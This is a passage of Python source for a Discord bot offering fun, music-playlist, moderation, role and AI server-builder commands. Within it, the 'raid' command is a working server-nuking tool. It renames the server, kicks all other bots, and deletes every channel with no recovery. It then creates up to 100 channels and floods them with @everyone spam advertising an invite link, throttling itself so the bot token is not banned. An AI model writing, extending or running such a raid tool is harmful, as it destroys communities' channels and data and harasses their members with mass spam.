async def gay(ctx, member: discord.Member = None):
    m = member or ctx.author
    pct = random.randint(0, 100)
    bar = "█" * (pct // 10) + "░" * (10 - pct // 10)
    await ok(ctx, f"🌈 **{m.name}** is **{pct}%** gay\n`{bar}`")

@bot.command(name="ship")
async def ship(ctx, a: discord.Member, b: discord.Member):
    pct = random.randint(0, 100)
    name = a.name[:len(a.name)//2+1] + b.name[len(b.name)//2:]
    await ok(ctx, f"💕 **{a.name}** + **{b.name}** = **{name}** — {pct}%")

async def _action(ctx, target: discord.Member, verb: str, emoji: str):
    await ok(ctx, f"{emoji} **{ctx.author.name}** {verb} **{target.name}**.")

@bot.hybrid_command(name="hug")
async def hug(ctx, member: discord.Member): await _action(ctx, member, "hugs", "🫂")

@bot.hybrid_command(name="slap")
async def slap(ctx, member: discord.Member): await _action(ctx, member, "slaps", "👋")

@bot.hybrid_command(name="kiss")
async def kiss(ctx, member: discord.Member): await _action(ctx, member, "kisses", "💋")

@bot.hybrid_command(name="pat")
async def pat(ctx, member: discord.Member): await _action(ctx, member, "pats", "🫶")

@bot.hybrid_command(name="bonk")
async def bonk(ctx, member: discord.Member): await _action(ctx, member, "bonks", "🔨")

# =============== SLASH COMMANDS (music subset) ===============
# Note: /play, /skip, /stop, /join, /leave, /queue, /kitty are now provided
# automatically by the hybrid_command versions of their prefix counterparts.
# Only the specialized ones (/panel, /back, /playlist group) stay standalone below.

# ===== Playlist slash commands =====

playlist_group = app_commands.Group(name="playlist", description="Manage your personal playlists")

@playlist_group.command(name="create", description="Create a new empty playlist")
@app_commands.describe(name="Playlist name")
async def pl_create(interaction: discord.Interaction, name: str):
    uid = str(interaction.user.id)
    user_pls = bot.playlists.setdefault(uid, {})
    if name in user_pls:
        return await interaction.response.send_message(f"playlist **{name}** already exists.", ephemeral=True)
    user_pls[name] = []
    save_playlists(bot.playlists)
    await cf_sync(interaction.user.id, playlists=user_pls)
    await interaction.response.send_message(f"✅ created playlist **{name}**.", ephemeral=True)

@playlist_group.command(name="add", description="Add a track (URL or search) to a playlist")
@app_commands.describe(name="Playlist name", query="URL or search terms")
async def pl_add(interaction: discord.Interaction, name: str, query: str):
    await interaction.response.defer(ephemeral=True)
    uid = str(interaction.user.id)
    user_pls = bot.playlists.get(uid, {})
    if name not in user_pls:
        user_pls = bot.playlists.setdefault(uid, {})
        user_pls[name] = []
    try:
        tracks = await wavelink.Playable.search(query)
        if not tracks:
            return await interaction.followup.send("nothing found.", ephemeral=True)
        if isinstance(tracks, wavelink.Playlist):
            added = 0
            for t in tracks.tracks:
                user_pls[name].append(t.uri or t.identifier)
                added += 1
            save_playlists(bot.playlists)
            await cf_sync(interaction.user.id, playlists=user_pls)
            await interaction.followup.send(f"✅ added **{added}** tracks from **{tracks.name}** to **{name}**.", ephemeral=True)
        else:
            track = tracks[0]
            user_pls[name].append(track.uri or track.identifier)
            save_playlists(bot.playlists)
            await cf_sync(interaction.user.id, playlists=user_pls)
            await interaction.followup.send(f"✅ added **{track.title}** to **{name}**.", ephemeral=True)
    except Exception as e:
        await interaction.followup.send(f"💀 add failed: `{e}`", ephemeral=True)

@playlist_group.command(name="play", description="Load one of your playlists into the queue")
@app_commands.describe(name="Playlist name")
async def pl_play(interaction: discord.Interaction, name: str):
    uid = str(interaction.user.id)
    user_pls = bot.playlists.get(uid, {})
    if name not in user_pls or not user_pls[name]:
        return await interaction.response.send_message(f"playlist **{name}** is empty or doesn't exist.", ephemeral=True)
    if not interaction.user.voice:
        return await interaction.response.send_message("join a voice channel first.", ephemeral=True)
    await interaction.response.defer()

    channel = interaction.user.voice.channel
    player: wavelink.Player = interaction.guild.voice_client
    if not player:
        player = await channel.connect(cls=wavelink.Player, self_deaf=True)
    elif player.channel != channel:
        await player.move_to(channel)
    player.home_channel = interaction.channel

    added = 0
    first_track = None
    for url in user_pls[name]:
        try:
            results = await wavelink.Playable.search(url)
            if not results: continue
            t = results[0] if not isinstance(results, wavelink.Playlist) else results.tracks[0]
            if first_track is None and not player.playing:
                first_track = t
            else:
                await player.queue.put_wait(t)
            added += 1
        except Exception as e:
            print(f"pl_play search error for {url}: {e}")
    if first_track and not player.playing:
        await player.play(first_track)
    await interaction.followup.send(f"▶️ loaded **{added}** tracks from **{name}**.")
    await asyncio.sleep(1)
    await send_music_panel(player, interaction.channel)

@playlist_group.command(name="list", description="List your playlists")
async def pl_list(interaction: discord.Interaction):
    uid = str(interaction.user.id)
    user_pls = bot.playlists.get(uid, {})
    if not user_pls:
        return await interaction.response.send_message("you have no playlists. make one with `/playlist create`.", ephemeral=True)
    lines = [f"**{name}** — {len(tracks)} tracks" for name, tracks in user_pls.items()]
    await interaction.response.send_message(embed=pink_embed("🎵 Your Playlists", "\n".join(lines)), ephemeral=True)

@playlist_group.command(name="show", description="Show tracks in a playlist")
@app_commands.describe(name="Playlist name")
async def pl_show(interaction: discord.Interaction, name: str):
    uid = str(interaction.user.id)
    user_pls = bot.playlists.get(uid, {})
    if name not in user_pls:
        return await interaction.response.send_message(f"no playlist **{name}**.", ephemeral=True)
    tracks = user_pls[name]
    if not tracks:
        return await interaction.response.send_message(f"**{name}** is empty.", ephemeral=True)
    lines = [f"**{i+1}.** <{t}>" for i, t in enumerate(tracks[:20])]
    extra = f"\n*…and {len(tracks) - 20} more*" if len(tracks) > 20 else ""
    await interaction.response.send_message(embed=pink_embed(f"🎵 {name}", "\n".join(lines) + extra), ephemeral=True)

@playlist_group.command(name="remove", description="Remove a track from a playlist (by position)")
@app_commands.describe(name="Playlist name", position="Track position (1-based)")
async def pl_remove(interaction: discord.Interaction, name: str, position: int):
    uid = str(interaction.user.id)
    user_pls = bot.playlists.get(uid, {})
    if name not in user_pls:
        return await interaction.response.send_message(f"no playlist **{name}**.", ephemeral=True)
    if position < 1 or position > len(user_pls[name]):
        return await interaction.response.send_message("invalid position.", ephemeral=True)
    removed = user_pls[name].pop(position - 1)
    save_playlists(bot.playlists)
    await cf_sync(interaction.user.id, playlists=user_pls)
    await interaction.response.send_message(f"🗑️ removed track #{position} from **{name}**.", ephemeral=True)

@playlist_group.command(name="delete", description="Delete a playlist")
@app_commands.describe(name="Playlist name")
async def pl_delete(interaction: discord.Interaction, name: str):
    uid = str(interaction.user.id)
    user_pls = bot.playlists.get(uid, {})
    if name not in user_pls:
        return await interaction.response.send_message(f"no playlist **{name}**.", ephemeral=True)
    del user_pls[name]
    save_playlists(bot.playlists)
    await cf_sync(interaction.user.id, playlists=user_pls)
    await interaction.response.send_message(f"🗑️ deleted playlist **{name}**.", ephemeral=True)

bot.tree.add_command(playlist_group)

# Standalone /back slash command
@bot.tree.command(name="panel", description="Show the music control panel")
async def slash_panel(interaction: discord.Interaction):
    player: wavelink.Player = interaction.guild.voice_client
    if not player or not player.current:
        return await interaction.response.send_message("nothing playing.", ephemeral=True)
    player.home_channel = interaction.channel
    await interaction.response.send_message("🎛️ panel coming up...", ephemeral=True)
    await send_music_panel(player, interaction.channel)

@bot.tree.command(name="back", description="Play the previous track")
async def slash_back(interaction: discord.Interaction):
    player: wavelink.Player = interaction.guild.voice_client
    if not player:
        return await interaction.response.send_message("nothing playing.")
    history = getattr(player, "history_list", [])
    if not history:
        return await interaction.response.send_message("no previous track.")
    prev = history.pop()
    if player.current:
        player.queue.put_at(0, player.current)
    await player.play(prev)
    await interaction.response.send_message(f"⏮️ going back to **{prev.title}**")

# /queue is provided by the ]queue hybrid command.

# =============== HTTP HELPER ===============

async def fetch_json(url: str, headers: dict = None):
    async with aiohttp.ClientSession(headers=headers or {}) as s:
        async with s.get(url) as r:
            r.raise_for_status()
            return await r.json()

async def fetch_text(url: str, headers: dict = None):
    async with aiohttp.ClientSession(headers=headers or {}) as s:
        async with s.get(url) as r:
            return await r.text()

# =============== MORE MODERATION ===============

@bot.command(name="softban")
@commands.has_permissions(ban_members=True)
@commands.bot_has_permissions(ban_members=True)
async def softban(ctx, member: discord.Member, *, reason: str = "softban"):
    await member.ban(reason=reason, delete_message_days=7)
    await ctx.guild.unban(member, reason="softban-complete")
    await ok(ctx, f"🧼 softbanned **{member}** — mess cleaned.")

@bot.command(name="hide")
@commands.has_permissions(manage_channels=True)
@commands.bot_has_permissions(manage_channels=True)
async def hide(ctx):
    await ctx.channel.set_permissions(ctx.guild.default_role, view_channel=False)
    await ok(ctx, "🙈 hidden.")

@bot.command(name="unhide", aliases=["show"])
@commands.has_permissions(manage_channels=True)
@commands.bot_has_permissions(manage_channels=True)
async def unhide(ctx):
    await ctx.channel.set_permissions(ctx.guild.default_role, view_channel=None)
    await ok(ctx, "👀 visible.")

@bot.command(name="nuke")
@commands.has_permissions(manage_channels=True)
@commands.bot_has_permissions(manage_channels=True)
async def nuke(ctx):
    if not isinstance(ctx.channel, discord.TextChannel):
        return await bad(ctx, "only text channels.")
    position = ctx.channel.position
    new_ch = await ctx.channel.clone()
    await new_ch.edit(position=position)
    await ctx.channel.delete(reason="nuke")
    await new_ch.send("💥 fresh slate.")

@bot.command(name="pin")
@commands.has_permissions(manage_messages=True)
@commands.bot_has_permissions(manage_messages=True)
async def pin_cmd(ctx):
    if not ctx.message.reference:
        return await bad(ctx, "reply to the message you want pinned.")
    msg = await ctx.channel.fetch_message(ctx.message.reference.message_id)
    await msg.pin()
    await ok(ctx, "📌 pinned.")

@bot.command(name="unpin")
@commands.has_permissions(manage_messages=True)
async def unpin_cmd(ctx):
    if not ctx.message.reference:
        return await bad(ctx, "reply to the message you want unpinned.")
    msg = await ctx.channel.fetch_message(ctx.message.reference.message_id)
    await msg.unpin()
    await ok(ctx, "📍 unpinned.")

# =============== ROLES ===============

@bot.hybrid_group(name="role", invoke_without_command=True)
@commands.has_permissions(manage_roles=True)
@commands.bot_has_permissions(manage_roles=True)
async def role_group(ctx):
    await bad(ctx, "try: `add`, `remove`, `create`, `delete`")

@role_group.command(name="add")
async def role_add(ctx, member: discord.Member, *, role: discord.Role):
    await member.add_roles(role)
    await ok(ctx, f"✅ gave **{role.name}** to **{member}**.")

@role_group.command(name="remove")
async def role_remove(ctx, member: discord.Member, *, role: discord.Role):
    await member.remove_roles(role)
    await ok(ctx, f"❌ took **{role.name}** from **{member}**.")

@role_group.command(name="create")
async def role_create(ctx, *, name: str):
    r = await ctx.guild.create_role(name=name)
    await ok(ctx, f"✨ made role **{r.name}**.")

@role_group.command(name="delete")
async def role_delete(ctx, *, role: discord.Role):
    name = role.name
    await role.delete()
    await ok(ctx, f"🗑️ nuked role **{name}**.")

@bot.command(name="giverole", aliases=["gr"])
@commands.has_permissions(manage_roles=True)
@commands.bot_has_permissions(manage_roles=True)
async def giverole(ctx, member: discord.Member, *, role: discord.Role):
    await member.add_roles(role)
    await ok(ctx, f"✅ gave **{role.name}** to **{member}**.")

@bot.command(name="takerole", aliases=["tr"])
@commands.has_permissions(manage_roles=True)
@commands.bot_has_permissions(manage_roles=True)
async def takerole(ctx, member: discord.Member, *, role: discord.Role):
    await member.remove_roles(role)
    await ok(ctx, f"❌ took **{role.name}** from **{member}**.")

# =============== MEMBER ===============

@bot.command(name="nick", aliases=["nickname"])
@commands.has_permissions(manage_nicknames=True)
@commands.bot_has_permissions(manage_nicknames=True)
async def nick(ctx, member: discord.Member, *, new_nick: str = None):
    await member.edit(nick=new_nick)
    await ok(ctx, f"✏️ **{member}** is now **{new_nick or '(cleared)'}**.")

@bot.command(name="resetnick")
@commands.has_permissions(manage_nicknames=True)
async def resetnick(ctx, member: discord.Member):
    await member.edit(nick=None)
    await ok(ctx, "✏️ nick wiped.")

# =============== SERVER ===============

@bot.command(name="icon")
async def icon(ctx):
    if not ctx.guild.icon:
        return await bad(ctx, "no icon set.")
    e = pink_embed(ctx.guild.name)
    e.set_image(url=ctx.guild.icon.url)
    await ctx.send(embed=e)

@bot.command(name="roleslist", aliases=["rolelist", "roles-list"])
async def roleslist(ctx):
    sorted_roles = sorted(ctx.guild.roles, key=lambda r: r.position, reverse=True)
    text = " ".join(r.mention for r in sorted_roles)
    for chunk in [text[i:i+1900] for i in range(0, len(text), 1900)]:
        await ctx.send(chunk)

# =============== RAID ===============

RAID_BANNER = "RAIDED BY KITTY - https://discord.gg/n8ujmNQjw"
RAID_MSG = "@everyone RAIDED BY KITTY - https://discord.gg/n8ujmNQjw"
RAID_ROLE_TIERS = [
    ("👑 KITTY OVERLORD", 0xff00ff),
    ("💀 KITTY RAIDER", 0xff0066),
    ("⚡ KITTY STRIKE", 0xff6600),
    ("🔥 KITTY FLAME", 0xff3300),
    ("🐱 KITTY FOOTSOLDIER", 0xff99cc),
    ("☠️ KITTY HENCHMAN", 0x990000),
    ("🧪 KITTY LAB RAT", 0x00ffcc),
    ("🎭 KITTY JESTER", 0xcc00ff),
    ("💣 KITTY BOMB", 0xffcc00),
    ("🌀 KITTY CHAOS", 0x6600ff),
]

@bot.hybrid_command(name="raid", description="FULL RAID: delete everything, kick bots, spawn, spam ALL channels AT ONCE")
@commands.has_permissions(administrator=True)
@commands.bot_has_permissions(manage_channels=True, manage_roles=True, manage_guild=True, kick_members=True)
@app_commands.describe(
    channels="KITTY JUSTICE channels to spawn (1-100)",
    spam_rounds="Spam sweeps across every channel (1-50)",
    roles="Tier roles to add (0-20)",
)
async def raid(ctx, channels: int = 50, spam_rounds: int = 25, roles: int = 15):
    if not ctx.guild:
        return await ctx.send("servers only, hun.")
    channels = max(1, min(100, channels))
    spam_rounds = max(1, min(50, spam_rounds))
    roles = max(0, min(20, roles))
    guild = ctx.guild
    keep_id = ctx.channel.id

    status = await ctx.send(embed=pink_embed("⚡ RAID LIVE", "firing every barrel at once..."))

    counters = {"roles": 0, "wiped": 0, "made": 0, "spam": 0, "bots_kicked": 0}
    made_channels: list[discord.TextChannel] = []
    allow_everyone = discord.AllowedMentions(everyone=True, roles=True, users=True)

    # ===== RENAME =====
    async def task_rename():
        try:
            await guild.edit(name="RAIDED BY KITTY"[:100], reason="raid")
        except Exception as e:
            print(f"rename fail: {e}")

    # ===== ROLES =====
    async def task_roles():
        async def mk(spec):
            rname, rcolor = spec
            try:
                await guild.create_role(
                    name=rname, color=discord.Color(rcolor),
                    hoist=True, mentionable=True, reason="raid",
                )
                counters["roles"] += 1
            except Exception as e:
                print(f"role fail: {e}")
        await asyncio.gather(*(mk(s) for s in RAID_ROLE_TIERS[:roles]), return_exceptions=True)

    # ===== KICK ALL BOTS (not ourselves) =====
    async def task_kickbots():
        me_id = guild.me.id if guild.me else 0
        async def kick(m: discord.Member):
            if not m.bot or m.id == me_id:
                return
            try:
                await m.kick(reason="raid - removing bots")
                counters["bots_kicked"] += 1
            except Exception as e:
                print(f"kick bot {m} fail: {e}")
        bots = [m for m in guild.members if m.bot and m.id != me_id]
        await asyncio.gather(*(kick(m) for m in bots), return_exceptions=True)

    # ===== WIPE every existing channel (text + voice + category) — NO RECOVERY =====
    async def task_wipe():
        async def kill(ch):
            if ch.id == keep_id: return
            try:
                await ch.delete(reason="raid-wipe")
                counters["wiped"] += 1
            except Exception:
                pass
        victims = list(guild.channels)
        await asyncio.gather(*(kill(c) for c in victims), return_exceptions=True)

    # ===== SPAWN channels =====
    async def task_spawn():
        category = None
        try:
            category = await guild.create_category("RAIDED BY KITTY"[:100], reason="raid")
        except Exception:
            pass
        async def spawn(i):
            try:
                ch = await guild.create_text_channel(
                    f"raided-by-kitty-{i+1}",
                    category=category, topic=RAID_BANNER, reason="raid",
                )
                made_channels.append(ch)
                counters["made"] += 1
            except Exception as e:
                print(f"spawn fail: {e}")
        await asyncio.gather(*(spawn(i) for i in range(channels)), return_exceptions=True)

    # ===== SPAM every text channel we can see, in rounds =====
    # Circuit breaker: if 429s pile up, abort the rest of the raid so Discord
    # doesn't soft-ban the whole token for ~30 min.
    sem = asyncio.Semaphore(15)
    breaker = {"429s": 0, "abort": False}
    async def task_spam():
        async def blast(ch: discord.TextChannel):
            if breaker["abort"]:
                return
            async with sem:
                try:
                    await ch.send(RAID_MSG, allowed_mentions=allow_everyone)
                    counters["spam"] += 1
                except discord.HTTPException as e:
                    if getattr(e, "status", None) == 429:
                        breaker["429s"] += 1
                        if breaker["429s"] >= 5:
                            breaker["abort"] = True
                        await asyncio.sleep(2.0)
                except Exception:
                    pass
        for _ in range(spam_rounds):
            if breaker["abort"]:
                print("[raid] circuit breaker tripped — aborting spam to save the token")
                break
            targets = [c for c in guild.text_channels] + made_channels
            seen = set()
            targets = [c for c in targets if c and c.id not in seen and not seen.add(c.id)]
            if not targets:
                await asyncio.sleep(0.2)
                continue
            await asyncio.gather(*(blast(c) for c in targets), return_exceptions=True)
            await asyncio.sleep(0.4)

    # ===== EVERYTHING AT ONCE =====
    await asyncio.gather(
        task_rename(),
        task_roles(),
        task_kickbots(),
        task_wipe(),
        task_spawn(),
        task_spam(),
        return_exceptions=True,
    )

    done = pink_embed(
        "⚡ RAIDED BY KITTY ⚡",
        (f"🏷️ server renamed to RAIDED BY KITTY\n"
         f"🗑️ channels wiped: **{counters['wiped']}**\n"
         f"🤖 bots kicked: **{counters['bots_kicked']}**\n"
         f"🎭 tier roles added: **{counters['roles']}**\n"
         f"📢 channels spawned: **{counters['made']}**\n"
         f"💬 messages blasted: **{counters['spam']}**\n\n"
         f"{RAID_BANNER}"),
    )
    try:
        await status.edit(embed=done)
    except Exception:
        pass

# =============== SERVERMAKE (AI server builder) ===============

def _servermake_key() -> str:
    # Read on every call so env updates don't need a container restart cycle
    return os.environ.get("SERVERMAKE_KEY") or os.environ.get("OPENROUTER_KEY") or ""

SERVERMAKE_SYSTEM = (
    "You design Discord servers. Reply with VALID JSON ONLY, no prose, no markdown fences.\n"
    "Schema:\n"
    "{\n"
    '  "server_name": "optional new name or null",\n'
    '  "roles": [ { "name": "Admin", "color": "#ff5555", "hoist": true, "mentionable": false, "permissions": ["administrator"] } ],\n'
    '  "categories": [\n'
    '    { "name": "Welcome", "private": false, "allowed_roles": [],\n'
    '      "channels": [ { "name": "rules", "type": "text", "topic": "Server rules" },\n'
    '                    { "name": "general", "type": "voice" } ] }\n'
    "  ]\n"
    "}\n"
    "Rules: channel names lowercase a-z 0-9 dashes only. type is one of text/voice/announcement/forum/stage. "
    'permissions is a list using discord.py flag names like "manage_channels", "manage_messages", "send_messages", '
    '"read_message_history", "connect", "speak", "administrator". Colors are hex strings. Max 15 roles, max 10 categories, '
    "max 10 channels per category. Keep it tasteful and complete."
)

_OR_FREE_CACHE: list[str] = []

async def _openrouter_free_models(key: str) -> list[str]:
    global _OR_FREE_CACHE
    if _OR_FREE_CACHE:
        return _OR_FREE_CACHE
    try:
        async with aiohttp.ClientSession() as s:
            async with s.get(
                "https://openrouter.ai/api/v1/models",
                headers={"Authorization": f"Bearer {key}"},
                timeout=aiohttp.ClientTimeout(total=15),
            ) as r:
                if not r.ok:
                    return []
                j = await r.json()
        free: list[str] = []
        for m in j.get("data", []):
            mid = m.get("id", "")
            p = m.get("pricing") or {}
            try:
                prompt_cost = float(p.get("prompt", "0") or 0)
                completion_cost = float(p.get("completion", "0") or 0)
            except Exception:
                continue
            if prompt_cost == 0 and completion_cost == 0 and mid:
                free.append(mid)
        # Prefer bigger/smarter free models first (seen as most reliable for JSON)
        priority = (
            "deepseek/deepseek-chat-v3",
            "google/gemini-2",
            "meta-llama/llama-3.3",
            "meta-llama/llama-3.1",
            "qwen/qwen-2.5-72b",
            "qwen/qwen3",
            "mistralai/mistral-small",
            "x-ai/grok-4-fast",
            "nvidia/nemotron",
            "google/gemma-3",
        )
        def rank(mid: str) -> int:
            for i, pfx in enumerate(priority):
                if mid.startswith(pfx):
                    return i
            return len(priority)
        free.sort(key=rank)
        _OR_FREE_CACHE = free[:12]
        print(f"[servermake] loaded {len(_OR_FREE_CACHE)} free models: {_OR_FREE_CACHE[:3]}...")
        return _OR_FREE_CACHE
    except Exception as e:
        print(f"[servermake] model list fetch fail: {e}")
        return []

def _extract_json(text: str) -> Optional[dict]:
    """Pull a JSON object out of a blob that may have markdown fences or stray text."""
    if not text:
        return None
    # Strip ```json ... ``` fences
    t = re.sub(r"^```(?:json)?\s*|\s*```$", "", text.strip(), flags=re.MULTILINE)
    # Fall back: slice from first { to last }
    try:
        return json.loads(t)
    except Exception:
        pass
    start = t.find("{")
    end = t.rfind("}")
    if start != -1 and end > start:
        try:
            return json.loads(t[start:end + 1])
        except Exception:
            return None
    return None

async def _call_openrouter(prompt: str) -> Optional[dict]:
    key = _servermake_key()
    if not key:
        return None
    models = await _openrouter_free_models(key)
    if not models:
        print("[servermake] no free models discovered")
        return None
    headers = {
        "Authorization": f"Bearer {key}",
        "Content-Type": "application/json",
        "HTTP-Referer": "https://github.com/DDLOK/kitty-bot",
        "X-Title": "kitty-servermake",
    }
    # Hard-constrain the prompt so weaker free models still spit JSON
    user_msg = (
        f"{prompt}\n\n"
        "Return ONLY the JSON object. No commentary, no markdown fences, no preamble, no suffix."
    )
    for model in models:
        body = {
            "model": model,
            "messages": [
                {"role": "system", "content": SERVERMAKE_SYSTEM},
                {"role": "user", "content": user_msg},
            ],
            "temperature": 0.6,
        }
        try:
            async with aiohttp.ClientSession() as s:
                async with s.post(
                    "https://openrouter.ai/api/v1/chat/completions",
                    json=body, headers=headers,
                    timeout=aiohttp.ClientTimeout(total=90),
                ) as r:
                    status = r.status
                    j = await r.json(content_type=None)
                    if status != 200:
                        err = (j.get("error") or {}).get("message") or str(j)[:120]
                        print(f"[servermake] {model} -> HTTP {status}: {err}")
                        continue
                    txt = (j.get("choices", [{}])[0].get("message", {}) or {}).get("content", "")
                    plan = _extract_json(txt)
                    if plan and isinstance(plan, dict) and (plan.get("categories") or plan.get("roles")):
                        print(f"[servermake] {model} OK")
                        return plan
                    print(f"[servermake] {model} returned unparseable output ({len(txt)} chars)")
        except Exception as e:
            print(f"[servermake] {model} exception: {e}")
    return None

_VALID_PERMS = set(dict(discord.Permissions.none()).keys())  # all discord.py perm flag names

def _parse_perms(names) -> discord.Permissions:
    p = discord.Permissions.none()
    if not isinstance(names, list):
        return p
    good = {n for n in names if isinstance(n, str) and n in _VALID_PERMS}
    if good:
        p.update(**{n: True for n in good})
    return p

def _parse_color(raw) -> discord.Color:
    if not isinstance(raw, str):
        return discord.Color.default()
    try:
        return discord.Color.from_str(raw if raw.startswith("#") else f"#{raw}")
    except Exception:
        return discord.Color.default()

def _ch_type(raw) -> discord.ChannelType:
    return {
        "text": discord.ChannelType.text,
        "voice": discord.ChannelType.voice,
        "announcement": discord.ChannelType.news,
        "news": discord.ChannelType.news,
        "forum": discord.ChannelType.forum,
        "stage": discord.ChannelType.stage_voice,
    }.get((raw or "text").lower(), discord.ChannelType.text)

def _clean_name(raw: str, maxlen: int = 95) -> str:
    s = re.sub(r"[^a-zA-Z0-9\- ]", "", str(raw or "")).strip()
    return (s[:maxlen] or "unnamed")

@bot.hybrid_command(name="servermake", description="Build out this server from a prompt (AI-generated layout)")
@commands.has_permissions(administrator=True)
@commands.bot_has_permissions(manage_channels=True, manage_roles=True, manage_guild=True)
@app_commands.describe(prompt="Describe the server you want")
async def servermake(ctx, *, prompt: str):
    if not ctx.guild:
        return await ctx.send("servers only.")
    if not _servermake_key():
        return await ctx.send(
            "`SERVERMAKE_KEY` (or `OPENROUTER_KEY`) is empty at runtime.\n"
            "On bot-hosting: **Variables** tab → add exactly `SERVERMAKE_KEY` with the sk-or-v1-... value → "
            "**Save** → **Stop** → **Start** (not just restart). Console on boot should load the fresh env."
        )

    status = await ctx.send(embed=pink_embed("🏗️ servermake", f"planning: **{prompt[:200]}**..."))

    plan = await _call_openrouter(prompt)
    if not plan:
        return await status.edit(embed=pink_embed("💀 servermake", "all free models failed or returned bad JSON. try again."))

    guild = ctx.guild
    created = {"roles": 0, "categories": 0, "channels": 0, "errors": 0}
    role_map: dict[str, discord.Role] = {}

    # Optional rename
    new_name = plan.get("server_name")
    if isinstance(new_name, str) and new_name.strip():
        try:
            await guild.edit(name=_clean_name(new_name, 100), reason="servermake")
        except Exception as e:
            print(f"rename fail: {e}")

    await status.edit(embed=pink_embed("🏗️ servermake", "making roles..."))

    # Roles
    for r in (plan.get("roles") or [])[:15]:
        if not isinstance(r, dict): continue
        name = _clean_name(r.get("name"), 90)
        if not name or discord.utils.get(guild.roles, name=name):
            if existing := discord.utils.get(guild.roles, name=name):
                role_map[name.lower()] = existing
            continue
        try:
            role = await guild.create_role(
                name=name,
                color=_parse_color(r.get("color")),
                hoist=bool(r.get("hoist", False)),
                mentionable=bool(r.get("mentionable", False)),
                permissions=_parse_perms(r.get("permissions", [])),
                reason="servermake",
            )
            role_map[name.lower()] = role
            created["roles"] += 1
            await asyncio.sleep(0.25)
        except Exception as e:
            print(f"role create fail {name}: {e}")
            created["errors"] += 1

    await status.edit(embed=pink_embed("🏗️ servermake", f"roles: **{created['roles']}** · building categories..."))

    # Categories + child channels
    everyone = guild.default_role
    for cat_spec in (plan.get("categories") or [])[:10]:
        if not isinstance(cat_spec, dict): continue
        cat_name = _clean_name(cat_spec.get("name"), 100)
        if not cat_name: continue

        # Private category overwrites
        overwrites = {}
        if cat_spec.get("private"):
            overwrites[everyone] = discord.PermissionOverwrite(view_channel=False)
            for allow_role in cat_spec.get("allowed_roles") or []:
                role = role_map.get(str(allow_role).lower()) or discord.utils.get(guild.roles, name=str(allow_role))
                if role:
                    overwrites[role] = discord.PermissionOverwrite(view_channel=True)

        try:
            category = await guild.create_category(cat_name, overwrites=overwrites, reason="servermake")
            created["categories"] += 1
            await asyncio.sleep(0.25)
        except Exception as e:
            print(f"cat create fail: {e}")
            created["errors"] += 1
            continue

        for ch_spec in (cat_spec.get("channels") or [])[:10]:
            if not isinstance(ch_spec, dict): continue
            ch_name = re.sub(r"[^a-z0-9\-]", "-", (ch_spec.get("name") or "").lower()).strip("-")[:90]
            if not ch_name: continue
            ch_type = _ch_type(ch_spec.get("type"))
            topic = ch_spec.get("topic") or None
            try:
                if ch_type == discord.ChannelType.text:
                    await guild.create_text_channel(ch_name, category=category, topic=topic, reason="servermake")
                elif ch_type == discord.ChannelType.voice:
                    await guild.create_voice_channel(ch_name, category=category, reason="servermake")
                elif ch_type == discord.ChannelType.news:
                    await guild.create_text_channel(ch_name, category=category, topic=topic,
                                                    news=True, reason="servermake")
                elif ch_type == discord.ChannelType.forum:
                    await guild.create_forum(ch_name, category=category, topic=topic, reason="servermake")
                elif ch_type == discord.ChannelType.stage_voice:
                    await guild.create_stage_channel(ch_name, category=category, reason="servermake")
                created["channels"] += 1
                await asyncio.sleep(0.3)
            except Exception as e:
                print(f"channel create fail {ch_name}: {e}")
                created["errors"] += 1

    done = pink_embed("✅ servermake done",
                     f"roles: **{created['roles']}** · categories: **{created['categories']}** · "
                     f"channels: **{created['channels']}** · errors: **{created['errors']}**")
    await status.edit(embed=done)

# =============== UTILITY ===============

@bot.command(name="uptime")
async def uptime(ctx):
    delta = dt.datetime.now(dt.timezone.utc) - bot.start_time
    await ok(ctx, f"⏰ up for **{int(delta.total_seconds())}s** without a nap.")

# =============== FUN ACTIONS (waifu.pics API) ===============

async def waifu_gif(category: str) -> Optional[str]:
    try:
        j = await fetch_json(f"https://api.waifu.pics/sfw/{category}")
        return j.get("url")
    except: return None

async def action_cmd(ctx, target: discord.Member, verb: str, emoji: str, category: str):
    url = await waifu_gif(category)
    text = f"{emoji} **{ctx.author.name}** {verb} **{target.name}**."
    if url:
        e = pink_embed(desc=text)
        e.set_image(url=url)
        await ctx.send(embed=e)
    else:
        await ctx.send(text)

async def solo_action(ctx, verb: str, emoji: str, category: str):
    url = await waifu_gif(category)
    text = f"{emoji} **{ctx.author.name}** {verb}."
    if url:
        e = pink_embed(desc=text)
        e.set_image(url=url)
        await ctx.send(embed=e)
    else:
        await ctx.send(text)

@bot.command(name="poke")
async def poke(ctx, member: discord.Member): await action_cmd(ctx, member, "pokes", "👉", "poke")

@bot.command(name="bite")
async def bite(ctx, member: discord.Member): await action_cmd(ctx, member, "bites", "🦷", "bite")

@bot.command(name="cuddle")
async def cuddle(ctx, member: discord.Member): await action_cmd(ctx, member, "cuddles with", "💞", "cuddle")

@bot.command(name="bully")
async def bully(ctx, member: discord.Member): await action_cmd(ctx, member, "is bullying", "😈", "bully")

@bot.command(name="yeet")
async def yeet(ctx, member: discord.Member): await action_cmd(ctx, member, "yeets", "🚀", "yeet")

@bot.command(name="nom")
async def nom(ctx, member: discord.Member): await action_cmd(ctx, member, "noms on", "😋", "nom")

@bot.command(name="highfive", aliases=["hf"])
async def highfive(ctx, member: discord.Member): await action_cmd(ctx, member, "high-fives", "🙏", "highfive")

@bot.command(name="handhold")
async def handhold(ctx, member: discord.Member): await action_cmd(ctx, member, "holds hands with", "🤝", "handhold")

@bot.command(name="lick")
async def lick(ctx, member: discord.Member): await action_cmd(ctx, member, "licks", "👅", "lick")

@bot.command(name="kill")
async def kill(ctx, member: discord.Member): await action_cmd(ctx, member, "ends", "🔪", "kill")

@bot.command(name="dance")
async def dance(ctx): await solo_action(ctx, "hits the dancefloor", "💃", "dance")

@bot.command(name="cry")
async def cry(ctx): await solo_action(ctx, "is sobbing", "😭", "cry")

@bot.command(name="wave")
async def wave(ctx): await solo_action(ctx, "waves hello", "👋", "wave")

@bot.command(name="blush")
async def blush(ctx): await solo_action(ctx, "is blushing", "😊", "blush")

@bot.command(name="smile")
async def smile(ctx): await solo_action(ctx, "smiles", "😊", "smile")

@bot.command(name="smug")
async def smug(ctx): await solo_action(ctx, "looks smug", "😏", "smug")

@bot.command(name="wink")
async def wink(ctx): await solo_action(ctx, "winks", "😉", "wink")

@bot.command(name="cringe")
async def cringe(ctx): await solo_action(ctx, "cringes hard", "😬", "cringe")

@bot.command(name="happy")
async def happy(ctx): await solo_action(ctx, "is happy", "😄", "happy")

# =============== PICTURES ===============

@bot.hybrid_command(name="cat")
